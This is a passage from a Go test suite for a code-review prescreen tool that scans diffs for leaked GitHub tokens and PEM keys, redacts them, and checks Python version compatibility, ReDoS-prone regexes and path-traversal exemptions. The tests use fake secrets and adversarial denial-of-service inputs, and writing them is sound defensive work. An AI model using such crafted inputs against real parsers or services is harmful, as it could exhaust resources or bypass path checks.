		for _, h := range thymeHits {
			if h.RuleID == "perf_web_render_blocking" {
				foundThyme = true
				break
			}
		}
		if !foundThyme {
			t.Errorf("r6_thymeleaf_perf: missed perf_web_render_blocking; got %+v", thymeHits)
		}

		// 64 KiB linear-time check on .html with CommentHTMLBlock | CommentTemplateBraces.
		advHTML := "<!-- " + strings.Repeat("{x<", 22000) + " -->"
		start := time.Now()
		code, isCmt := StripLeadingComments(advHTML, CommentHTMLBlock|CommentTemplateBraces)
		if !isCmt || code != "" {
			t.Fatalf("r6_64k_html_template: got isCmt=%v len=%d, want true len=0", isCmt, len(code))
		}
		if dt := time.Since(start); dt > testutil.LinearBudget(2*time.Second) {
			t.Fatalf("r6_64k_html_template (%d bytes) took %v (> %v)", len(advHTML), dt, testutil.LinearBudget(2*time.Second))
		}
	})
}

func TestRunnerOptionsAndJSONContract(t *testing.T) {
	repo := filepath.Join(t.TempDir(), "runner_repo")
	writeTestFile(t, filepath.Join(repo, "pyproject.toml"), "[project]\nname = \"demo\"\nrequires-python = \">=3.11\"\n")
	secretTok := "ghp_" + strings.Repeat("ToggleSecret", 3)
	loaderCode := "from pathlib import Path\n\nTOKEN = \"" + secretTok + "\"\ndef load_all(p: Path) -> str:\n    return p.read_text(encoding=\"utf-8\")\n"
	writeTestFile(t, filepath.Join(repo, "src", "loader.py"), loaderCode)
	diffText := buildAddedDiff("src/loader.py", loaderCode)

	// 1. EnablePerfPrescreen = false skips perf_prescreen while keeping secret_scan active.
	rep := RunStaticPrescreens(repo, Options{
		DiffText:            diffText,
		ChangedPaths:        []string{"src/loader.py"},
		EnablePerfPrescreen: Bool(false),
	})
	if len(rep.Checks) != 4 {
		t.Fatalf("expected 4 checks, got %d", len(rep.Checks))
	}
	if rep.Checks[0].Name != "secret_scan" || rep.Checks[0].Status != checks.StatusFail {
		t.Fatalf("expected secret_scan FAIL, got %+v", rep.Checks[0])
	}
	if strings.Contains(rep.Checks[0].Detail, secretTok) {
		t.Fatalf("raw secret leaked in secret_scan detail: %q", rep.Checks[0].Detail)
	}
	if rep.Checks[1].Name != "python_compat" || rep.Checks[1].Status != checks.StatusPass ||
		rep.Checks[1].Detail != "Python >=3.11 compatible (1 file(s) checked)" {
		t.Fatalf("unexpected python_compat check: %+v", rep.Checks[1])
	}
	if rep.Checks[2].Name != "perf_prescreen" || rep.Checks[2].Status != checks.StatusPass ||
		rep.Checks[2].Detail != `skipped (bar.performance_audit_mode = "off" / bar.performance_audit = false)` {
		t.Fatalf("unexpected perf_prescreen check: %+v", rep.Checks[2])
	}
	if rep.Checks[3].Name != "dedup_prescreen" || rep.Checks[3].Status != checks.StatusPass ||
		rep.Checks[3].Detail != "0 advisory duplication warnings" {
		t.Fatalf("unexpected dedup_prescreen check: %+v", rep.Checks[3])
	}
	if len(rep.PerfFindings) != 0 || len(rep.DedupFindings) != 0 || len(rep.SecretFindings) != 1 {
		t.Fatalf("unexpected finding counts: secret=%d perf=%d dedup=%d", len(rep.SecretFindings), len(rep.PerfFindings), len(rep.DedupFindings))
	}

	// 2. 0 changed Python files detail string matches Python 1:1.
	noPyRep := RunStaticPrescreens(repo, Options{
		DiffText:     "",
		ChangedPaths: []string{"README.md"},
	})
	if noPyRep.Checks[1].Detail != "skipped (0 changed Python files; requires Python >=3.11)" {
		t.Fatalf("unexpected 0-py detail: %q", noPyRep.Checks[1].Detail)
	}

	// 3. NoPrescreens returns empty slices serialized as JSON `[]`, NEVER `null`.
	skipRep := RunStaticPrescreens(repo, Options{
		DiffText:     diffText,
		ChangedPaths: []string{"src/loader.py"},
		NoPrescreens: true,
	})
	rawJSON, err := json.Marshal(skipRep)
	if err != nil {
		t.Fatalf("json.Marshal skipRep: %v", err)
	}
	jsonStr := string(rawJSON)
	for _, wantSub := range []string{
		`"findings":[]`,
		`"secret_findings":[]`,
		`"compat_findings":[]`,
		`"perf_findings":[]`,
		`"dedup_findings":[]`,
		`"checks":[]`,
	} {
		if !strings.Contains(jsonStr, wantSub) {
			t.Fatalf("expected non-null empty array %s in JSON: %s", wantSub, jsonStr)
		}
	}

	// 4. ToDict redacts snippets defensively and preserves nil line as JSON null.
	fNilLine := PrescreenFinding{
		Category: CategorySecret,
		RuleID:   "github_token",
		Severity: SeverityFail,
		Path:     "src/x.py",
		Line:     nil,
		Summary:  "test",
		Snippet:  "raw=" + secretTok,
	}
	d := fNilLine.ToDict()
	if d["line"] != nil {
		t.Fatalf("expected nil line in ToDict, got %v", d["line"])
	}
	snipStr, _ := d["snippet"].(string)
	if strings.Contains(snipStr, secretTok) || !strings.Contains(snipStr, "ghp_***REDACTED***") {
		t.Fatalf("ToDict failed defense-in-depth redaction: %q", snipStr)
	}

	// 5. secret_scan and python_compat check details redact secrets embedded in filenames.
	t.Run("secret_in_filename_redacted_in_secret_and_compat_check_details", func(t *testing.T) {
		secDir := t.TempDir()
		writeTestFile(t, filepath.Join(secDir, "pyproject.toml"), "[project]\nrequires-python = \">=3.11\"\n")
		secretPyRel := "src/leak_" + secretTok + ".py"
		secretPySrc := "msg = f\"{\\\"nested\\\"}\"\nTOKEN = \"" + secretTok + "\"\n"
		writeTestFile(t, filepath.Join(secDir, filepath.FromSlash(secretPyRel)), secretPySrc)
		secDiff := buildAddedDiff(secretPyRel, secretPySrc)

		rep := RunStaticPrescreens(secDir, Options{
			DiffText:             secDiff,
			ChangedPaths:         []string{secretPyRel},
			EnablePerfPrescreen:  Bool(false),
			EnableDedupPrescreen: Bool(false),
		})
		for _, chk := range rep.Checks {
			if strings.Contains(chk.Detail, secretTok) {
				t.Fatalf("check %q leaked secret-in-filename in Detail: %q", chk.Name, chk.Detail)
			}
		}
	})
}

func TestAdversarialLinearTimeAndStackSafety(t *testing.T) {
	const depth = 50000

	// 1. 50,000 nested f-strings & braces in PEP 701 scanner: zero stack overflow, O(N) time.
	var fstrBuilder strings.Builder
	fstrBuilder.Grow(depth * 5)
	for i := 0; i < depth; i++ {
		if i%2 == 0 {
			fstrBuilder.WriteString(`f"{`)
		} else {
			fstrBuilder.WriteString(`f'{`)
		}
	}
	fstrBuilder.WriteString("x")
	for i := depth - 1; i >= 0; i-- {
		if i%2 == 0 {
			fstrBuilder.WriteString(`}"`)
		} else {
			fstrBuilder.WriteString(`}'`)
		}
	}
	nestedFStr := "v = " + fstrBuilder.String() + "\n"

	t0 := time.Now()
	_ = ScanPEP701Violations(nestedFStr, "adv_fstr.py", PythonVersion{3, 11})
	if dt := time.Since(t0); dt > testutil.LinearBudget(2*time.Second) {
		t.Fatalf("50k nested f-strings took too long (possible non-linear blowup): %v", dt)
	} else {
		t.Logf("50k nested f-strings: %v", dt)
	}

	// 2. 5,000 lines of unclosed `type a[` in PEP 701 scanner: zero O(N^2) blowup.
	unclosedTypes := strings.Repeat("type a[\n", 5000)
	t1 := time.Now()
	_ = ScanPEP701Violations(unclosedTypes, "adv_type.py", PythonVersion{3, 11})
	if dt := time.Since(t1); dt > testutil.LinearBudget(2*time.Second) {
		t.Fatalf("5k unclosed type brackets took too long: %v", dt)
	} else {
		t.Logf("5k unclosed type brackets: %v", dt)
	}

	// 3. 50,000 nested regex quantifiers `((((...))))+` in HasNestedQuantifier: zero stack overflow, O(N) time.
	nestedRegex := strings.Repeat("(", depth) + "a+" + strings.Repeat(")", depth) + "+"
	t2 := time.Now()
	if !HasNestedQuantifier(nestedRegex) {
		t.Fatalf("expected HasNestedQuantifier to detect 50k nested quantifier")
	}
	if dt := time.Since(t2); dt > testutil.LinearBudget(2*time.Second) {
		t.Fatalf("50k nested regex quantifiers took too long: %v", dt)
	} else {
		t.Logf("50k nested regex quantifiers: %v", dt)
	}

	// 4. Long single-line diff (100 KB) + large PEM block + repeated rejected prefixes: strictly O(N).
	longLine := "x = '" + strings.Repeat("Xgithub_pat_", 8000) + "'"
	longDiff := buildAddedDiff("src/big.py", longLine+"\n")
	t3 := time.Now()
	hits := ScanDiffSecrets(longDiff, "", nil)
	_ = RedactSecretsInText(longDiff)
	if len(hits) != 0 {
		t.Fatalf("expected 0 hits on rejected prefixes, got %d", len(hits))
	}
	if dt := time.Since(t3); dt > testutil.LinearBudget(2*time.Second) {
		t.Fatalf("100KB repeated prefix secret scan/redaction took too long: %v", dt)
	} else {
		t.Logf("100KB repeated prefix secret scan+redact: %v", dt)
	}

	// 5. Large multiline PEM block redaction (10,000 lines): linear time, zero leaks.
	pemLines := make([]string, 0, 10002)
	pemLines = append(pemLines, "+-----BEGIN "+"PRIVATE KEY-----")
	for i := 0; i < 10000; i++ {
		pemLines = append(pemLines, "+MIIEsecretLinePayload1234567890")
	}
	pemLines = append(pemLines, "+-----END "+"PRIVATE KEY-----")
	bigPEM := strings.Join(pemLines, "\n") + "\n"
	t4 := time.Now()
	redPEM := RedactSecretsInText(bigPEM)
	if strings.Contains(redPEM, "MIIEsecretLinePayload") {
		t.Fatalf("large PEM block leaked key material")
	}
	if dt := time.Since(t4); dt > testutil.LinearBudget(2*time.Second) {
		t.Fatalf("10k-line PEM redaction took too long: %v", dt)
	} else {
		t.Logf("10k-line PEM redaction: %v", dt)
	}

	// 6. LP1-R1-2: 64 KiB single-line adversarial regex extraction (C#, Rust, Perl) must stay strictly O(L).
	t.Run("LP1_R1_2_linear_regex_extract_64k", func(t *testing.T) {
		tmpRepo := t.TempDir()
		advCases := []struct {
			name string
			path string
			line string
		}{
			{"cs_nested_match", "src/Adv.cs", strings.Repeat("Regex.Match(", 5500)},
			{"rs_unclosed_raw", "src/adv.rs", strings.Repeat(`Regex::new(r#" `, 4400)},
			{"rs_closed_raw_tail", "src/adv.rs", strings.Repeat(`Regex::new(r#" `, 4400) + `"#`},
			{"pl_qr_repeat", "lib/Adv.pm", strings.Repeat("qr/ ", 16000)},
		}
		for _, tc := range advCases {
			diff := buildAddedDiff(tc.path, tc.line+"\n")
			start := time.Now()
			_ = ScanDiffPerformance(tmpRepo, diff, "", []string{tc.path}, nil)
			if dt := time.Since(start); dt > testutil.LinearBudget(2*time.Second) {
				t.Fatalf("%s (%d bytes) took %v (> %v; non-linear blowup)", tc.name, len(tc.line), dt, testutil.LinearBudget(2*time.Second))
			}
		}

		// 64 KiB adversarial repeated block-comment openers through StripLeadingComments: strictly O(L).
		cmtAdv := []struct {
			name   string
			syntax CommentSyntax
			line   string
		}{
			{"c_block_64k", CommentCBlock, strings.Repeat("/* ", 22000)},
			{"ps_block_64k", CommentPSBlock, strings.Repeat("<# ", 22000)},
			{"html_block_64k", CommentHTMLBlock, strings.Repeat("<!-- ", 13000)},
			{"lua_lvl0_64k", CommentLuaBlock | CommentDashDash, strings.Repeat("--[[ ", 13000)},
			{"lua_lvl1_64k", CommentLuaBlock | CommentDashDash, strings.Repeat("--[=[ ", 11000)},
		}
		for _, tc := range cmtAdv {
			start := time.Now()
			code, isCmt := StripLeadingComments(tc.line, tc.syntax)
			if !isCmt || code != "" {
				t.Fatalf("%s: StripLeadingComments = (%q, %v), want (\"\", true)", tc.name, code, isCmt)
			}
			if dt := time.Since(start); dt > testutil.LinearBudget(2*time.Second) {
				t.Fatalf("%s (%d bytes) took %v (> %v; non-linear blowup)", tc.name, len(tc.line), dt, testutil.LinearBudget(2*time.Second))
			}
		}

		// C# findSecondArgPositions quote-desync & verbatim doubled-quote regressions.
		csCases := []struct {
			name string
			line string
		}{
			{"preceding_string_fake_call", `Log("calling Regex.IsMatch("); var ok = Regex.IsMatch(input, "(a+)+");`},
			{"verbatim_doubled_quote_backslash", `var ok = Regex.IsMatch(@"a""b\", "(a+)+");`},
		}
		for _, tc := range csCases {
			diff := buildAddedDiff("src/Re.cs", tc.line+"\n")
			hits := ScanDiffPerformance(tmpRepo, diff, "", []string{"src/Re.cs"}, nil)
			found := false
			for _, h := range hits {
				if h.RuleID == "perf_nested_quantifier_regex" {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("%s: missed perf_nested_quantifier_regex on %q; got %+v", tc.name, tc.line, hits)
			}
		}
	})

	t.Run("LP1_R2_linear_comments_64k", func(t *testing.T) {
		advCases := []struct {
			name    string
			syntax  CommentSyntax
			line    string
			wantCmt bool
		}{
			{
				name:    "lua_lvl65_almost_64k",
				syntax:  CommentLuaBlock | CommentDashDash,
				line:    "--[" + strings.Repeat("=", 65) + "[" + strings.Repeat("]"+strings.Repeat("=", 64), 1000),
				wantCmt: true,
			},
			{
				name:    "lua_lvl1000_almost_64k",
				syntax:  CommentLuaBlock | CommentDashDash,
				line:    "--[" + strings.Repeat("=", 1000) + "[" + strings.Repeat("]"+strings.Repeat("=", 999), 64),
				wantCmt: true,
			},
			{
				name:    "lua_lvl32k_unclosed_64k",
				syntax:  CommentLuaBlock | CommentDashDash,
				line:    "--[" + strings.Repeat("=", 32000) + "[" + strings.Repeat("]", 32000),
				wantCmt: true,
			},
			{
				name:    "nested_cblock_openers_64k",
				syntax:  CommentSlashSlash | CommentCBlockNested,
				line:    strings.Repeat("/* ", 22000),
				wantCmt: true,
			},
			{
				name:    "nested_cblock_balanced_64k",
				syntax:  CommentSlashSlash | CommentCBlockNested,
				line:    strings.Repeat("/* ", 11000) + strings.Repeat("*/ ", 11000),
				wantCmt: true,
			},
		}
		for _, tc := range advCases {
			start := time.Now()
			code, isCmt := StripLeadingComments(tc.line, tc.syntax)
			if isCmt != tc.wantCmt || (tc.wantCmt && code != "") {
				t.Fatalf("%s: StripLeadingComments = (%q, %v), want (\"\", %v)", tc.name, code, isCmt, tc.wantCmt)
			}
			if dt := time.Since(start); dt > testutil.LinearBudget(2*time.Second) {
				t.Fatalf("%s (%d bytes) took %v (> %v; non-linear blowup)", tc.name, len(tc.line), dt, testutil.LinearBudget(2*time.Second))
			}
		}
	})

	t.Run("LP1_R3_linear_comments_64k", func(t *testing.T) {
		advCases := []struct {
			name    string
			syntax  CommentSyntax
			line    string
			wantCmt bool
		}{
			{
				name:    "slash_cr_repeat_64k",
				syntax:  CommentSlashSlash | CommentCBlock,
				line:    strings.Repeat("//\r", 22000),
				wantCmt: true,
			},
			{
				name:    "html_bang_repeat_64k",
				syntax:  CommentHTMLBlock,
				line:    strings.Repeat("<!-- --!>", 7500),
				wantCmt: true,
			},
			{
				name:    "html_dash_spam_64k",
				syntax:  CommentHTMLBlock,
				line:    "<!--" + strings.Repeat("-", 65536),
				wantCmt: true,
			},
			{
				name:    "html_unclosed_cr_64k",
				syntax:  CommentHTMLBlock,
				line:    strings.Repeat("<!--\r", 13000),
				wantCmt: true,
			},
			{
				name:    "java_bsu_line_64k",
				syntax:  CommentSlashSlash | CommentCBlock | CommentJavaUnicode,
				line:    "// " + strings.Repeat(`\u`, 32768),
				wantCmt: true,
			},
			{
				name:    "java_long_u_line_64k",
				syntax:  CommentSlashSlash | CommentCBlock | CommentJavaUnicode,
				line:    `// \` + strings.Repeat("u", 65536),
				wantCmt: true,
			},
			{
				name:    "java_bsu_block_64k",
				syntax:  CommentSlashSlash | CommentCBlock | CommentJavaUnicode,
				line:    "/* " + strings.Repeat(`\u`, 32768) + " */",
				wantCmt: true,
			},
			{
				name:    "scala_bsu_nested_64k",
				syntax:  CommentSlashSlash | CommentCBlockNested | CommentJavaUnicode,
				line:    "/* " + strings.Repeat(`\u`, 32768) + " */",
				wantCmt: true,
			},
			{
				name:    "lua_huge_eq_short_64k",
				syntax:  CommentLuaBlock | CommentDashDash,
				line:    "--[" + strings.Repeat("=", 65000) + "[" + "]]]",
				wantCmt: true,
			},
		}
		for _, tc := range advCases {
			start := time.Now()
			code, isCmt := StripLeadingComments(tc.line, tc.syntax)
			if isCmt != tc.wantCmt || (tc.wantCmt && code != "") {
				t.Fatalf("%s: StripLeadingComments = (%q, %v), want (\"\", %v)", tc.name, code, isCmt, tc.wantCmt)
			}
			if dt := time.Since(start); dt > testutil.LinearBudget(2*time.Second) {
				t.Fatalf("%s (%d bytes) took %v (> %v; non-linear blowup)", tc.name, len(tc.line), dt, testutil.LinearBudget(2*time.Second))
			}
		}
	})
}

func TestRound2PrescreensRegressions(t *testing.T) {
	// R1-1: prescreens_test.go itself must produce ZERO secret_scan findings.
	t.Run("R1-1_self_scan_zero_secrets", func(t *testing.T) {
		raw, err := os.ReadFile("prescreens_test.go")
		if err != nil {
			t.Fatalf("read prescreens_test.go: %v", err)
		}
		selfDiff := buildAddedDiff("internal/prescreens/prescreens_test.go", string(raw))
		hits := ScanDiffSecrets(selfDiff, "", nil)
		if len(hits) != 0 {
			t.Fatalf("prescreens_test.go triggered secret_scan findings: %+v", hits)
		}
	})

	// R1-2: tokenizePyPerf f-string expressions, PEP 701 nested quotes, format specs, and \N{ escapes.
	t.Run("R1-2_perf_fstring_expressions_and_pep701", func(t *testing.T) {
		src := strings.Join([]string{
			`import re, requests, subprocess`,
			`async def h(url: str, x: int) -> str:`,
			`    a = f"{requests.get(url)}"`,
			`    b = f"{x:#>10}"`,
			`    c = f'{x:">10}'`,
			`    d = f"{x:{requests.post(url)}}"`,
			`    e = f"\N{SNOWMAN}{requests.put(url)}"`,
			`    f = rf"\{requests.delete(url)}"`,
			`    return a + b + c + d + e + f`,
			`def loops(xs: list[str], d: dict[str, str]) -> None:`,
			`    for x in xs:`,
			`        log(f"{subprocess.run(['id'])}")`,
			`        y = f"{d["a("]}"`,
			`        z = f"{re.compile(r'(a+)+')}"`,
			`    re.compile(r"[a-z]+")`,
		}, "\n") + "\n"
		added := map[int]bool{}
		for ln := 1; ln <= 15; ln++ {
			added[ln] = true
		}
		hits := extractPyASTPerfFindings(src, "src/fstr_perf.py", added, maxFindingsPerCategory)
		has := func(ruleID string, line int) bool {
			for _, h := range hits {
				if h.RuleID == ruleID && h.Line != nil && *h.Line == line {
					return true
				}
			}
			return false
		}
		for _, wantLine := range []int{3, 6, 7, 8} {
			if !has("perf_async_blocking_io", wantLine) {
				t.Fatalf("expected perf_async_blocking_io at line %d, got %+v", wantLine, hits)
			}
		}
		if !has("perf_hot_loop_call", 12) {
			t.Fatalf("expected perf_hot_loop_call for subprocess.run inside f-string at line 12, got %+v", hits)
		}
		if !has("perf_nested_quantifier_regex", 14) {
			t.Fatalf("expected perf_nested_quantifier_regex inside f-string at line 14, got %+v", hits)
		}
		if !has("perf_hot_loop_call", 14) {
			t.Fatalf("expected perf_hot_loop_call for re.compile inside f-string at line 14, got %+v", hits)
		}
		// Line 15 is OUTSIDE the for loop; PEP 701 `f"{d["a("]}"` on line 13 must NOT desync parenDepth!
		if has("perf_hot_loop_call", 15) {
			t.Fatalf("PEP 701 nested quote with '(' desynced parenDepth and falsely flagged line 15: %+v", hits)
		}

		// Adversarial \N{ without closing '}' must remain strictly O(N).
		advN := `s = f"` + strings.Repeat(`\N{`, 25000) + `"` + "\n"
		t0 := time.Now()
		_ = tokenizePyPerf(advN)
		if dt := time.Since(t0); dt > testutil.LinearBudget(2*time.Second) {
			t.Fatalf("25k unclosed \\N{ in tokenizePyPerf too slow: %v", dt)
		}

		// Deeply nested f-strings in tokenizePyPerf must terminate safely under depth cap.
		deepF := "v = " + strings.Repeat(`f"{`, 5000) + "x" + strings.Repeat(`}"`, 5000) + "\n"
		t1 := time.Now()
		_ = tokenizePyPerf(deepF)
		if dt := time.Since(t1); dt > testutil.LinearBudget(2*time.Second) {
			t.Fatalf("5k nested f-strings in tokenizePyPerf too slow: %v", dt)
		}
	})

	// R1-3: lambda parameter commas vs body-terminating commas.
	t.Run("R1-3_lambda_parameter_commas", func(t *testing.T) {
		src := strings.Join([]string{
			`import re, time`,
			`def work(xs):`,
			`    for x in xs:`,
			`        fn = lambda a, b: re.compile(r"[a-z]+")`,
			`        call(lambda a, b: a + b, re.compile(r"[a-z]+"))`,
			`async def h():`,
			`    cb = lambda a, b: time.sleep(1)`,
		}, "\n") + "\n"
		added := map[int]bool{4: true, 5: true, 7: true}
		hits := extractPyASTPerfFindings(src, "src/lambdas.py", added, maxFindingsPerCategory)
		if len(hits) != 1 || hits[0].RuleID != "perf_hot_loop_call" || hits[0].Line == nil || *hits[0].Line != 5 {
			t.Fatalf("expected single perf_hot_loop_call on line 5 only, got %+v", hits)
		}
	})

	// R1-4: EOF unclosed f-string / expression / format-spec frames fail on both >=3.11 and >=3.12.
	t.Run("R1-4_eof_unclosed_fstring_frames", func(t *testing.T) {
		cases := []struct {
			name    string
			src     string
			wantSub string
		}{
			{"unclosed_single_no_nl", `x = f"hello`, "unterminated f-string literal"},
			{"unclosed_triple_nl", "x = f\"\"\"hello\n", "unterminated f-string literal"},
			{"unclosed_expr", `x = f"{a`, "expecting '}'"},
			{"unclosed_format_spec", `x = f"{a:10`, "expecting '}'"},
		}
		for _, ver := range []PythonVersion{{3, 11}, {3, 12}} {
			for _, tc := range cases {
				hits := ScanPEP701Violations(tc.src, "src/eof.py", ver)
				if len(hits) != 1 || hits[0].RuleID != "python_syntax_compat" || hits[0].Severity != SeverityFail ||
					!strings.Contains(hits[0].Summary, tc.wantSub) {
					t.Fatalf("ver=%s case=%s: unexpected hits %+v", ver, tc.name, hits)
				}
			}
		}
	})

	// R1-5: CRLF normalization in ScanPEP701Violations and extractPyASTPerfFindings.
	t.Run("R1-5_crlf_normalization", func(t *testing.T) {
		crlfValid := "x = f\"hello \\\r\nworld\"\r\n"
		for _, ver := range []PythonVersion{{3, 11}, {3, 12}} {
			if hits := ScanPEP701Violations(crlfValid, "src/crlf_ok.py", ver); len(hits) != 0 {
				t.Fatalf("ver=%s expected 0 hits on valid CRLF line continuation, got %+v", ver, hits)
			}
		}
		crlfExprBS := "x = f\"{1 + \\\r\n2}\"\r\n"
		hits311 := ScanPEP701Violations(crlfExprBS, "src/crlf_bs.py", PythonVersion{3, 11})
		if len(hits311) != 1 || hits311[0].RuleID != "pep701_fstring_backslash" {
			t.Fatalf("3.11 CRLF expr backslash: expected pep701_fstring_backslash, got %+v", hits311)
		}
		hits312 := ScanPEP701Violations(crlfExprBS, "src/crlf_bs.py", PythonVersion{3, 12})
		if len(hits312) != 0 {
			t.Fatalf("3.12 CRLF expr backslash: expected 0 hits, got %+v", hits312)
		}

		crlfPerf := "import re\r\nfor x in [1]:\r\n    re.compile(r'[a-z]+')\r\n"
		perfHits := extractPyASTPerfFindings(crlfPerf, "src/crlf_perf.py", map[int]bool{3: true}, 10)
		if len(perfHits) != 1 || perfHits[0].RuleID != "perf_hot_loop_call" || *perfHits[0].Line != 3 {
			t.Fatalf("CRLF perf AST scan mismatch: %+v", perfHits)
		}
	})

	// R1-6 & R1-14: unprefixed PEM footer (LF & CRLF) must never panic, both directly and via ScanPEP701Violations.
	t.Run("R1-6_R1-14_unprefixed_pem_footer_no_panic", func(t *testing.T) {
		hdr := "-----BEGIN " + "PRIVATE KEY-----"
		ftr := "-----END " + "PRIVATE KEY-----"
		secretBody := "MIIEunprefixedSecretBody9876543210"

		for _, sep := range []string{"\n", "\r\n"} {
			rawPEM := hdr + sep + secretBody + sep + ftr + sep + "AFTER = 1" + sep
			red := RedactSecretsInText(rawPEM)
			if strings.Contains(red, secretBody) {
				t.Fatalf("unprefixed PEM body leaked (sep=%q): %q", sep, red)
			}
			if !strings.Contains(red, ftr) || !strings.Contains(red, "AFTER = 1") {
				t.Fatalf("unprefixed PEM footer or trailing line corrupted (sep=%q): %q", sep, red)
			}
		}

		// All 4 PEM footer variants (unprefixed LF & CRLF, diff added '+', diff deleted '-', diff context ' '):
		// diff-deleted "------END PRIVATE KEY-----" must stay "------END PRIVATE KEY-----"
		// (NEVER corrupted to "***REDACTED PEM KEY MATERIAL*** -----END PRIVATE KEY-----").
		footerCases := []struct {
			name     string
			inLine   string
			wantLine string
		}{
			{"unprefixed_lf", ftr, ftr},
			{"unprefixed_crlf", ftr + "\r", ftr + "\r"},
			{"diff_added", "+" + ftr, "+" + ftr},
			{"diff_deleted", "-" + ftr, "-" + ftr},
			{"diff_context", " " + ftr, " " + ftr},
		}
		for _, tc := range footerCases {
			got, stillInBody := redactPEMLine(tc.inLine, true)
			if stillInBody {
				t.Fatalf("%s: expected inPEMBody=false after footer, got true (out=%q)", tc.name, got)
			}
			if got != tc.wantLine {
				t.Fatalf("%s: redactPEMLine(%q, true) = %q, want %q", tc.name, tc.inLine, got, tc.wantLine)
			}
		}
		deletedDiffPEM := "-" + hdr + "\n-" + secretBody + "\n-" + ftr + "\n"
		redDeleted := RedactSecretsInText(deletedDiffPEM)
		if strings.Contains(redDeleted, secretBody) {
			t.Fatalf("deleted diff PEM body leaked: %q", redDeleted)
		}
		if !strings.Contains(redDeleted, "\n-"+ftr+"\n") {
			t.Fatalf("deleted diff PEM footer corrupted: %q", redDeleted)
		}
		if strings.Contains(redDeleted, "***REDACTED PEM KEY MATERIAL*** "+ftr) {
			t.Fatalf("deleted diff PEM footer falsely treated leading '-' as key material: %q", redDeleted)
		}

		// Via ScanPEP701Violations: multiline f-string expression with backslash + unprefixed PEM block.
		pyWithPEM := "x = f\"\"\"{'''\\n" + hdr + "\n" + secretBody + "\n" + ftr + "'''}\"\"\"\n"
		hits := ScanPEP701Violations(pyWithPEM, "src/pem_fstr.py", PythonVersion{3, 11})
		if len(hits) == 0 {
			t.Fatalf("expected pep701 finding on multiline f-string with backslash + PEM")
		}
		for _, h := range hits {
			if strings.Contains(h.Snippet, secretBody) {
				t.Fatalf("PEM body leaked in PEP 701 snippet: %q", h.Snippet)
			}
		}

		// R1-14 fast-path sanity check.
		if line, inBody := redactPEMLine("normal line without key", false); line != "normal line without key" || inBody {
			t.Fatalf("fast-path mismatch: %q, %v", line, inBody)
		}
		if line, inBody := redactPEMLine("mentions PRIVATE KEY without dashes", false); line != "mentions PRIVATE KEY without dashes" || inBody {
			t.Fatalf("no-header fast-path mismatch: %q, %v", line, inBody)
		}
	})

	// R1-7: 25,000 consecutive `@d` decorator lines run in linear time under -race.
	t.Run("R1-7_decorator_run_linear_time", func(t *testing.T) {
		var b strings.Builder
		b.Grow(25000*3 + 32)
		for i := 0; i < 25000; i++ {
			b.WriteString("@d\n")
		}
		b.WriteString("def f():\n    pass\n")
		t0 := time.Now()
		hits := extractPyASTPerfFindings(b.String(), "src/decs.py", map[int]bool{1: true, 25001: true}, 10)
		dt := time.Since(t0)
		if len(hits) != 0 {
			t.Fatalf("expected 0 hits, got %+v", hits)
		}
		if dt > testutil.LinearBudget(2*time.Second) {
			t.Fatalf("25,000 decorator lines took too long (possible O(S^2)): %v", dt)
		}
		t.Logf("25k decorator lines: %v", dt)
	})

	// R1-8 [dedup]: overlapping staged + working-tree diffs never double-report findings.
	t.Run("R1-8_dedup_secrets_and_perf", func(t *testing.T) {
		tok := "ghp_" + strings.Repeat("DedupTok99A1", 3)
		singleSecretDiff := buildAddedDiff("src/dup.py", "TOKEN = '"+tok+"'\n")
		secHits := ScanDiffSecrets(singleSecretDiff+singleSecretDiff, "", nil)
		if len(secHits) != 1 {
			t.Fatalf("expected 1 deduplicated secret finding, got %d: %+v", len(secHits), secHits)
		}

		repo := t.TempDir()
		perfSrc := "from pathlib import Path\ndef f(p: Path) -> str:\n    return p.read_text()\n"
		writeTestFile(t, filepath.Join(repo, "src", "dup_perf.py"), perfSrc)
		singlePerfDiff := buildAddedDiff("src/dup_perf.py", perfSrc)
		perfHits := ScanDiffPerformance(repo, singlePerfDiff+singlePerfDiff, "", []string{"src/dup_perf.py"}, nil)
		if len(perfHits) != 1 {
			t.Fatalf("expected 1 deduplicated perf finding, got %d: %+v", len(perfHits), perfHits)
		}
	})

	// R1-9: IsPathExempt & NormalizeExemptPatterns path cleaning, POSIX vs Windows, and policy guard.
	t.Run("R1-9_exempt_path_cleaning_and_policy_guard", func(t *testing.T) {
		norm := NormalizeExemptPatterns([]string{"./docs/nits/", "../escape", ".", "docs/nits/../other"})
		if len(norm) != 2 || norm[0] != "docs/nits" || norm[1] != "docs/other" {
			t.Fatalf("unexpected NormalizeExemptPatterns output: %#v", norm)
		}

		exempt := NormalizeExemptPatterns([]string{"docs/nits"})
		if !IsPathExempt("./docs/nits/perf.md", exempt) {
			t.Fatalf("expected ./docs/nits/perf.md to be exempt")
		}
		if IsPathExempt("docs/nits/../secret.py", exempt) {
			t.Fatalf("traversal docs/nits/../secret.py must NOT be exempt")
		}
		if IsPathExempt(`docs/nits/sub\.stewardkit.toml`, exempt) {
			t.Fatalf("policy file docs/nits/sub\\.stewardkit.toml must NOT be exempt")
		}
		if IsPathExempt(`docs/nits/sub\.stewardkit.local.toml`, exempt) {
			t.Fatalf("policy file docs/nits/sub\\.stewardkit.local.toml must NOT be exempt")
		}
		if IsPathExempt("docs/nits/.stewardkit.toml/.", exempt) {
			t.Fatalf("cleaned policy file docs/nits/.stewardkit.toml/. must NOT be exempt")
		}
		if IsPathExempt("..", exempt) || IsPathExempt("../docs/nits/a.md", exempt) || IsPathExempt(".", exempt) {
			t.Fatalf("dot/parent paths must fail closed")
		}
		// POSIX must preserve literal backslashes; Windows folds them.
		if isPathExemptWithOS(`docs\nits\secret.py`, exempt, false) {
			t.Fatalf("POSIX must NOT exempt literal backslash path docs\\nits\\secret.py")
		}
		if !isPathExemptWithOS(`docs\nits\secret.py`, exempt, true) {
			t.Fatalf("Windows should fold backslashes for docs\\nits\\secret.py")
		}
		if isPathExemptWithOS(`docs\nits\sub\.stewardkit.toml`, exempt, true) {
			t.Fatalf("Windows must NEVER exempt .stewardkit.toml")
		}
		if runtime.GOOS != "windows" && IsPathExempt(`docs\nits\secret.py`, exempt) {
			t.Fatalf("IsPathExempt on POSIX must NOT exempt docs\\nits\\secret.py")
		}
	})

	// R1-10: CaseInsensitiveSubpath in Options / toRepoRel.
	t.Run("R1-10_case_insensitive_subpath", func(t *testing.T) {
		tok := "ghp_" + strings.Repeat("SubPathCase1", 3)
		diff := buildAddedDiff("sub/pkg/app.py", "T = '"+tok+"'\n")
		repo := t.TempDir()

